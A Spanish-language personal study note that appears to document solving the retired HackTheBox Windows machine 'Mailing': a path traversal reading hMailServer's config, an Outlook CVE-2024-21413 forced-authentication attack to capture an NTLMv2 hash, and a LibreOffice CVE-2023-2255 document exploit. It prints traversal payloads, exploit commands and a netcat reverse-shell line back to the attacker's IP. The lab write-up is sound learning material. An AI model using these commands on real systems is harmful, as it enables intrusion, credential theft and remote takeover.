---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Mailing"
formato: máquina
leido: 
aliases:
  - HTB Mailing
  - Mailing
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-mailing

## De qué va

Máquina **Mailing** de HackTheBox (Windows, Media, retirada). Cadena **web → localadmin**: un **path traversal** lee el config de hMailServer, **CVE-2024-21413** (Outlook) fuerza la autenticación de una usuaria para robar su NTLMv2, y el privesc es **CVE-2023-2255** (LibreOffice) con un documento plantado en una carpeta vigilada.

## Cadena en una línea

`nmap` (hMailServer en 25/110/143/465/587/993, IIS 80, WinRM 5985) → `download.php?file=` con **path traversal** → `hMailServer.ini` con el hash MD5 del admin → crack (`homenetworkingadministrator`) → **CVE-2024-21413**: mando un mail con link UNC a mi `impacket-smbserver` → capturo NTLMv2 de `maya` → `john` (`m4y4ngs4ri`) → **WinRM** → **CVE-2023-2255** (LibreOffice 7.4): dejo un `.odt` malicioso en `C:\Important Documents` → `localadmin` lo abre → shell.

## Reconocimiento y path traversal

> **Técnica:** [[MOC - Reconocimiento web]] · [[Path traversal]] · [[Path traversal - matriz de referencia]]
>
> 1. `nmap` → **hMailServer** en los puertos de correo + IIS 80 + WinRM.
> 2. `download.php?file=instructions.pdf` es candidato a **path traversal**. `..\..\Windows\System32\drivers\etc\hosts` confirma. Leo el config de hMailServer:
>    ```
>    ..\..\..\Program+Files+(x86)\hMailServer\Bin\hMailServer.ini
>    ```
>    → `AdministratorPassword=<md5>` → crack a `homenetworkingadministrator`.

^foothold-pt

## Foothold — CVE-2024-21413 (Outlook forced auth)

> **Técnica:** [[MOC - AD envenenamiento y relay]] (coerción) · [[CVE-2024-21413 - Outlook forced authentication]] · [[Cracking offline - matriz de referencia]] · [[WinRM - matriz de referencia]]
>
> 1. Con el admin del servidor de correo puedo enviar mails. **CVE-2024-21413**: un link UNC en el cuerpo (con el prefijo `!` que evade Protected View) fuerza a Outlook a autenticar contra mi SMB.
>    ```bash
>    impacket-smbserver smbFolder $(pwd) -smb2support
>    python3 CVE-2024-21413.py --server mailing.htb --port 587 \
>      --username administrator@mailing.htb --password 'homenetworkingadministrator' \
>      --sender administrator@mailing.htb --recipient maya@mailing.htb \
>      --url "\\10.10.14.x\smbFolder\test.txt" --subject Test
>    ```
> 2. Capturo el NTLMv2 de `maya` → `john` → `m4y4ngs4ri`.
> 3. **Confirma:** `evil-winrm -u maya -p m4y4ngs4ri -i mailing.htb`; `user.txt`.

^foothold

## Root — CVE-2023-2255 (LibreOffice)

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[CVE-2023-2255 - LibreOffice ejecución por documento]] · [[Traer herramientas al objetivo]]
>
> 1. `type "C:\program files\libreoffice\program\version.ini"` → **7.4.0.1**, vulnerable a **CVE-2023-2255** (ejecución al abrir un documento con contenido manipulado).
>    ```bash
>    python3 CVE-2023-2255.py --cmd "cmd.exe /c C:\ProgramData\nc.exe -e cmd.exe 10.10.14.x 443" --output exploit.odt
>    ```
> 2. Subo `nc.exe` a `C:\ProgramData` y el `.odt` a `C:\Important Documents` (carpeta vigilada por `localadmin`). Al abrirlo, dispara la reverse shell.
> 3. **Confirma:** shell como `mailing\localadmin`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Path traversal]] · [[Cracking offline - matriz de referencia]] · [[MOC - AD envenenamiento y relay]] (coerción) (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-mailing`)
- [ ] Candidato a zettel: **CVE-2024-21413** — link UNC en un mail de Outlook → forced authentication / NTLM leak. Coerción por correo. Enlace naranja arriba.
- [ ] Candidato a zettel: **CVE-2023-2255** — ejecución al abrir un documento de LibreOffice; se combina con **plantar el archivo en una carpeta que alguien abre** (vector social/scheduled).

## Notas

Dos coerciones encadenadas: **UNC por correo** (Outlook autentica solo con previsualizar) para robar el hash de `maya`, y **documento plantado en carpeta vigilada** (LibreOffice) para que `localadmin` ejecute por mí. El path traversal es el abrelatas: el config de hMailServer guarda el hash del admin del correo, que es lo que habilita todo lo demás.
